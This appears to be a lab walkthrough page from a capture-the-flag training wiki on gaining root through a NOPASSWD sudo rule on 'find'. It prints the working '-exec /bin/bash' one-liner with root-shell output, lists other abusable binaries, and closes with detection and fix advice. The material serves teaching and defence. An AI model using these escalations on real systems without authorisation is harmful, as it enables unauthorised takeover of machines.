# C03 · Station A — NOPASSWD on `find` (GTFOBins) · ★☆☆☆

> **Chapter:** [[Chapter-03-Overview]] · **Next:** [[C03-Station-B-Writable-Sudo-Script]]
> **Host:** `hollow-dmz-01` (`target-sudo`) · **Target:** `/usr/bin/find` (root-owned, 0755, NOT SUID) under NOPASSWD sudo
> **The bug:** sudo runs `find` as root with any argv, and `find -exec` runs any command → root shell.

Sudo's cousin of [[C01-Station-A-GTFOBins-find]]: same binary, same `-exec` trick, different trigger (sudo instead of the SUID bit). The #1 sudo-privesc on CTF boxes and in real audits — a general-purpose tool with a GTFOBins "Sudo" entry in `sudo -l` ends the game in one command.

---

## 1. Exploit — do this first

```bash
labuser1@target-sudo:~$ sudo /usr/bin/find /tmp -maxdepth 0 -exec /bin/bash \;
root@target-sudo:/tmp# id
uid=0(root) gid=0(root) groups=0(root)
root@target-sudo:/tmp# cat /root/flag.txt
R2R{sud0_rules_rules_everything_around_me}
```

| Token | What it does |
|---|---|
| `sudo /usr/bin/find` | Run `find` as root — NOPASSWD, no prompt. |
| `/tmp -maxdepth 0` | Match one path (the start dir itself); don't walk the tree, so `-exec` fires exactly once. |
| `-exec /bin/bash \;` | For that one match, fork and run `/bin/bash` as root. |
| `\;` | Ends the `-exec` clause. Escaped so your shell passes a literal `;` to `find`. |

No `-p` needed: sudo already set real = effective = saved UID = 0 before `execve`, so the child bash has nothing to drop (contrast the SUID world of Chapter 01).

---

## 2. How you find it

```bash
labuser1@target-sudo:~$ sudo -l
User labuser1 may run the following commands on target-sudo:
    (ALL) NOPASSWD: /usr/bin/find
    (ALL) NOPASSWD: /opt/admin/backup.sh
    (ALL) NOPASSWD: /usr/sbin/rtr-health
    (ALL) NOPASSWD: /usr/bin/cat /var/log/app/*.log
    (ALL) NOPASSWD: /opt/admin/add-contact.sh *
```

`(ALL) NOPASSWD: /usr/bin/find` with no argument restriction = any argv, as root, no password. Look the binary up on [GTFOBins](https://gtfobins.github.io/) under "Sudo" — `find` is there, via `-exec`.

---

## 3. Why it works

Sudo's policy question is only *"is `/usr/bin/find` an allowed command for labuser1?"* — a textual match. It is, so sudo calls `setuid(0); setgid(0); execve("/usr/bin/find", argv, …)` and `find` starts as root. Sudo never inspects what the arguments mean, and `find -exec` is a documented "run anything" option, so granting sudo on `find` granted sudo on everything.

---

## 4. Pitfalls

- **`;` instead of `\;`** → `find: missing argument to -exec`. Escape it (`\;`) or quote it (`';'`) so `find` sees a literal semicolon.
- **Any single match works** — `sudo find . -maxdepth 0 -exec /bin/bash \;` or `sudo find /etc/passwd -exec /bin/bash \;`. `find` doesn't care *what* matches, only that one does.
- **Not just `find`** — `awk`, `vim`, `less`, `nano`, `man`, `env`, `sed`, `perl`, `python3`, `tar`, `unzip`, `ruby`, `gdb` all have GTFOBins "Sudo" entries. Learn the pattern, not the list.
- **`find` is not an "innocent" tool** from a privilege-boundary view — it's a general-purpose runtime with a documented shell escape.

---

## 5. Detect & fix

- **Detect:** grep every sudoers rule for GTFOBins binaries (`find`, `awk`, `vim`, `less`, …); any match hands the user root. The full GTFOBins-name sweep and the auditd `execve`+`euid=0` rule are in [[Blue-Team-Playbook]].
- **Fix:** drop the rule (`rm /etc/sudoers.d/rtr-a-find`). Structurally, never sudo a general-purpose tool — grant a narrow wrapper that does one thing, or prefer file capabilities. See [[Blue-Team-Playbook]].

---

## 6. What you learned

- Sudo on a general-purpose tool is sudo on `/bin/bash` — look it up on [GTFOBins](https://gtfobins.github.io/) rather than memorising recipes.
- `sudo -l` is step zero on every box; here it reveals five independent root paths.
- Sudo's policy match is textual, not semantic — the defender has to know `find -exec` reaches code. Same bug, SUID trigger: [[C01-Station-A-GTFOBins-find]].

> Next: [[C03-Station-B-Writable-Sudo-Script]] · Related: [[SUID-Privesc-Reference]] · [[Glossary]] · [[Blue-Team-Playbook]]
